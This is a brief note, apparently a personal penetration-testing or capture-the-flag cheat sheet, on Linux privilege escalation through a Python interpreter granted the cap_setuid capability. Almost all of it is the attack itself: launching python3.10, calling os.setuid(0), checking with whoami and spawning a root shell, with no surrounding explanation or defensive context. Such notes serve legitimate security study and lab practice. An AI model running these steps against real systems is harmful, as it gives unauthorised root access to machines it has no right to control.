# Priv Esc python cap_setuid
- /usr/bin/python3.10 cap_setuid=ep
- /usr/bin/python3.10
- import os
- os.setuid(0)
- os.system('whoami')
- os.system('sh')
